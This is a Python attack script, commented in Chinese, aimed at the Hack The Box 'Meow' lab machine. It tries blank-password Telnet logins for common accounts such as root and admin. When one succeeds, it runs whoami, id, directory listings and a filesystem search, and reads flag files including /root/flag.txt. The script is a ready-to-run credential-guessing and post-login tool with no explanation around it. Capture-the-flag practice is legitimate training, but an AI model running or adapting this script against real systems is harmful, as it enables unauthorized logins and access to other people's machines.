#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
使用telnetlib库攻击HTB Meow
这是Python标准库，专门处理Telnet协议
"""

import telnetlib
import time
import sys

def telnet_attack(host, port, username, password="", timeout=30):
    """使用telnetlib进行Telnet攻击"""
    print(f"\n[*] 尝试登录: {username}:{password if password else '(空密码)'}")
    print("=" * 60)
    
    try:
        # 创建Telnet连接
        print(f"[*] 连接到 {host}:{port}...")
        tn = telnetlib.Telnet(host, port, timeout=timeout)
        print("[+] 连接成功!")
        
        # 等待login提示
        print("[*] 等待登录提示...")
        try:
            output = tn.read_until(b"login:", timeout=10)
            print(f"[+] 收到提示:\n{output.decode('utf-8', errors='ignore')}")
        except:
            print("[-] 未收到'login:'提示，尝试继续...")
        
        # 发送用户名
        print(f"[*] 发送用户名: {username}")
        tn.write(username.encode('ascii') + b"\n")
        time.sleep(1)
        
        # 等待密码提示
        print("[*] 等待密码提示...")
        try:
            output = tn.read_until(b"Password:", timeout=10)
            print(f"[+] 收到密码提示:\n{output.decode('utf-8', errors='ignore')}")
        except:
            print("[-] 未收到'Password:'提示，尝试继续...")
        
        # 发送密码
        print(f"[*] 发送密码: {'(空)' if not password else password}")
        tn.write(password.encode('ascii') + b"\n")
        time.sleep(2)
        
        # 读取登录响应
        print("[*] 读取登录响应...")
        try:
            # 尝试读取一些数据
            output = tn.read_very_eager()
            if output:
                response_text = output.decode('utf-8', errors='ignore')
                print(f"[+] 登录响应:\n{response_text}")
                
                # 检查成功标志
                success_indicators = [
                    '$', '#', 'welcome', 'Welcome', 'WELCOME',
                    'meow', 'root@', 'Last login', 'Ubuntu', '@'
                ]
                
                for indicator in success_indicators:
                    if indicator in response_text:
                        print(f"\n{'='*60}")
                        print(f"[+] 登录成功! 检测到: '{indicator}'")
                        print(f"{'='*60}\n")
                        return True, tn
            else:
                print("[-] 未收到响应数据")
        except Exception as e:
            print(f"[-] 读取响应错误: {e}")
        
        tn.close()
        return False, None
        
    except Exception as e:
        print(f"[-] 连接错误: {e}")
        return False, None

def execute_commands(tn, commands):
    """执行命令列表"""
    print("\n" + "=" * 60)
    print("执行命令")
    print("=" * 60 + "\n")
    
    for cmd in commands:
        print(f"$ {cmd}")
        print("-" * 60)
        
        try:
            # 发送命令
            tn.write(cmd.encode('ascii') + b"\n")
            time.sleep(2)
            
            # 读取输出
            output = tn.read_very_eager()
            if output:
                output_text = output.decode('utf-8', errors='ignore')
                print(output_text)
            else:
                print("(无输出)")
                
        except Exception as e:
            print(f"错误: {e}")
        
        print()

def main():
    host = "10.129.98.72"
    port = 23
    
    print("=" * 60)
    print("HTB Meow 攻击 (使用telnetlib)")
    print("=" * 60)
    print(f"目标: {host}:{port}")
    print(f"时间: {time.strftime('%Y-%m-%d %H:%M:%S')}")
    print("=" * 60)
    
    # 尝试的用户名列表
    usernames = [
        "root",
        "admin",
        "meow",
        "user",
        "guest",
        "administrator"
    ]
    
    for username in usernames:
        success, tn = telnet_attack(host, port, username, "", timeout=30)
        
        if success:
            # 执行命令获取flag
            commands = [
                "whoami",
                "id",
                "pwd",
                "ls -la",
                "cat flag.txt",
                "cat /root/flag.txt",
                "find / -name 'flag.txt' 2>/dev/null",
                "cat ~/flag.txt"
            ]
            
            execute_commands(tn, commands)
            
            print("\n" + "=" * 60)
            print("[+] 攻击完成!")
            print("=" * 60)
            
            tn.close()
            return True
        
        print(f"[-] 用户名 '{username}' 登录失败\n")
        time.sleep(1)
    
    print("\n" + "=" * 60)
    print("[-] 所有尝试都失败了")
    print("=" * 60)
    
    return False

if __name__ == "__main__":
    try:
        success = main()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n\n[*] 攻击被中断")
        sys.exit(1)
